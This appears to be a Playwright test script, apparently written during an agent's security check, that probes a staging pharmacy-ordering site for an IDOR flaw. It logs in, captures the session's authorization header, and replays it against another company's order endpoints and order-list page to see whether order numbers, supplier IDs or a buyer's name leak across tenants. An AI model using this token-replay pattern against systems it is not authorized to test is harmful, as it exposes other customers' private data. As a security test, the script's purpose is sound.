import { test } from '@playwright/test';
const LINK = 'https://link-stg.arincare.com';
const OUT = '/private/tmp/claude-501/s/726137056718/scratchpad/ex9/';
test('seller B vs ARC order', async ({ page }) => {
  test.setTimeout(150_000);
  const gets: { url: string; auth?: string }[] = [];
  page.on('request', (r) => { if (r.method() === 'GET' && /\/v3\/.*orders/.test(r.url())) gets.push({ url: r.url(), auth: r.headers()['authorization'] }); });
  await page.goto(`${LINK}/login`, { waitUntil: 'networkidle' });
  await page.locator('input[data-vv-name="email"]').fill(process.env.ARINLINK_EMAIL!);
  await page.locator('input[data-vv-name="password"]').fill(process.env.ARINLINK_PASSWORD!);
  await page.keyboard.press('Enter');
  await page.waitForURL(/\/companies/, { timeout: 30_000 });
  await page.goto(`${LINK}/companies/FcHqAvszFm/orders/list`, { waitUntil: 'networkidle' });
  await page.waitForTimeout(3000);
  await page.getByRole('row').filter({ hasText: 'OR-261225-0143' }).first().getByText('ดูข้อมูลและแก้ไข').click();
  await page.waitForTimeout(3000);
  const seen = [...new Set(gets.map((g) => g.url.replace(/^https?:\/\/[^/]+/, '').replace(/\?.*/, '')))];
  console.log('GETS', seen.join(' , '));
  const auth = gets.find((g) => g.auth)?.auth;
  const api = new URL(gets[0].url).origin;
  const H = auth ? { authorization: auth } : {};
  for (const u of ['/v3/companies/VTWN00dKHa/arinlink/orders/202612-VXGDLF/detail', '/v3/companies/FcHqAvszFm/arinlink/orders/202612-VXGDLF/detail', '/v3/companies/VTWN00dKHa/arinlink/orders']) {
    const r = await page.request.get(api + u, { headers: H });
    const t = await r.text();
    const refs = [...new Set(t.match(/OR-\d{6}-\d{4}/g) || [])];
    const sup = [...new Set((t.match(/"supplier_id":\d+/g) || []))];
    console.log('TRY', r.status(), u, 'refs:', refs.length, refs.slice(0, 3).join(','), 'suppliers:', sup.join(','), 'buyer1469:', /Watcharin/.test(t));
  }
  await page.goto(`${LINK}/companies/VTWN00dKHa/orders/list`, { waitUntil: 'networkidle' });
  await page.waitForTimeout(3000);
  const body = await page.locator('body').innerText();
  console.log('UI-ARC', page.url(), 'leak:', /OR-26\d{4}-\d{4}/.test(body), body.replace(/\s+/g, ' ').slice(0, 200));
  await page.screenshot({ path: OUT + 'idor-ui.png' });
});
